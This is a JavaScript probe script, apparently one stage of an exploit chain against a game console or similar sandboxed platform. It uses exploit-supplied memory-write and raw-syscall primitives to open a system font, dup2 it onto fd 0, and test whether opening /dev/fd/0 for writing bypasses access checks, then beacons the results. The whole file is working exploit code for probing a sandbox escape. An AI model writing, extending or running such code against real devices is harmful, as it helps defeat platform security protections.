// probe225 — is /dev/fd dynamic fdescfs?  dup2 the font onto fd 0.
//
// probe224: getdents("/dev/fd") = ".", "..", "0", "1", "2" only, even with
// font=5 and dirfd=8 open.  Real fdescfs enumerates every open fd, so this is
// either a hidden-fd mount option or a static /dev/fd.  Distinguish:
//   open(font) -> ffd ; dup(0) -> saved ; dup2(ffd, 0)
//   lseek(0, SEEK_END)                 = 0x154e8 proves fd 0 is the font
//   open("/dev/fd/0", O_RDONLY) + lseek  = 0x154e8 => /dev/fd is dynamic
//   open("/dev/fd/0", O_WRONLY)          >= 0     => access bypass
// Restores fd 0 afterwards.  Nothing is written, nothing is truncated.
const p225_SYS_OPEN = 5;
const p225_SYS_CLOSE = 6;
const p225_SYS_DUP = 41;
const p225_SYS_DUP2 = 90;
const p225_SYS_LSEEK = 478;
const p225_SYS_RANDOMIZED_PATH = 602;

const p225_O_RDONLY = 0;
const p225_O_WRONLY = 1;
const p225_O_RDWR = 2;

globalThis.POC_ROUNDS = 5;
globalThis.POC_QUIET = false;

let p225_pbuf = 0;
let p225_lenptr = 0;
let p225_name = '';
let p225_font_fd = -1;
let p225_saved0 = -1;

function p225_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return null;
  const signed = BigInt.asIntN(64, prev[index]);
  if (signed < 0n || signed > BigInt(Number.MAX_SAFE_INTEGER)) return -1;
  return Number(signed);
}

function p225_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}

function p225_read_cstr(addr, max) {
  const base = native_context.stage.backing;
  let s = '';
  for (let i = 0; i < max; i++) {
    const c = stage_view.getUint8(addr - base + i);
    if (c === 0) break;
    s += String.fromCharCode(c);
  }
  return s;
}

function poc_prepare() {
  p225_pbuf = malloc(0x100);
  p225_lenptr = malloc(8);
  for (let i = 0; i < 0x100; i++) write8(p225_pbuf + i, 0);
  write64(p225_lenptr, 0x100);
  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [
      { rax: p225_SYS_RANDOMIZED_PATH, address: T.syscall_wrapper, args: [0, p225_pbuf, p225_lenptr], tag: 'rndpath' },
    ];
  }

  if (round === 1) {
    p225_name = p225_read_cstr(p225_pbuf, 0x40);
    const font = '/' + p225_name.replace(/^\/+/, '') + '/common/font/SST-Roman.otf';
    return [
      { rax: p225_SYS_OPEN, address: T.syscall_wrapper, args: [p225_str(font), p225_O_RDONLY, 0], tag: 'font' },
      { rax: p225_SYS_DUP, address: T.syscall_wrapper, args: [0], tag: 'dup0' },
    ];
  }

  if (round === 2) {
    p225_font_fd = p225_prev(1);
    p225_saved0 = p225_prev(2);
    beacon('P225_OPEN', `name=${p225_name}|font=${p225_font_fd}|saved0=${p225_saved0}`);
    if (p225_font_fd === null || p225_font_fd < 0) return [];
    return [
      { rax: p225_SYS_DUP2, address: T.syscall_wrapper, args: [p225_font_fd, 0], tag: 'dup2_font_0' },
      { rax: p225_SYS_LSEEK, address: T.syscall_wrapper, args: [0, 0, 2], tag: 'size0' },
    ];
  }

  if (round === 3) {
    const d2 = p225_prev(1);
    const sz0 = p225_prev(2);
    beacon('P225_DUP2', `dup2=${d2 === null ? 'null' : d2}|size0=${sz0 === null ? 'null' : sz0}`);
    return [
      { rax: p225_SYS_OPEN, address: T.syscall_wrapper, args: [p225_str('/dev/fd/0'), p225_O_RDONLY, 0], tag: 'devfd0_ro' },
      { rax: p225_SYS_OPEN, address: T.syscall_wrapper, args: [p225_str('/dev/fd/0'), p225_O_WRONLY, 0], tag: 'devfd0_w' },
      { rax: p225_SYS_OPEN, address: T.syscall_wrapper, args: [p225_str('/dev/fd/0'), p225_O_RDWR, 0], tag: 'devfd0_rw' },
    ];
  }

  const ro = p225_prev(1);
  const w = p225_prev(2);
  const rw = p225_prev(3);
  beacon('P225_DEVFD', `ro=${ro === null ? 'null' : ro}|w=${w === null ? 'null' : w}|rw=${rw === null ? 'null' : rw}`);
  // restore fd 0
  return [
    { rax: p225_SYS_DUP2, address: T.syscall_wrapper, args: [p225_saved0 < 0 ? 0 : p225_saved0, 0], tag: 'restore0' },
    { rax: p225_SYS_CLOSE, address: T.syscall_wrapper, args: [p225_saved0 < 0 ? 0 : p225_saved0], tag: 'close_saved' },
    { rax: p225_SYS_LSEEK, address: T.syscall_wrapper, args: [ro === null || ro < 0 ? 0 : ro, 0, 2], tag: 'size_ro' },
  ];
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 5;
}

function poc_finish() {
  const restore = p225_prev(1);
  const close = p225_prev(2);
  const sz = p225_prev(3);
  beacon(
    'P225',
    `restore=${restore === null ? 'null' : restore}|close=${close === null ? 'null' : close}` +
      `|ro_size=${sz === null ? 'null' : sz}|0x154e8=dynamic_fdescfs`,
  );
}
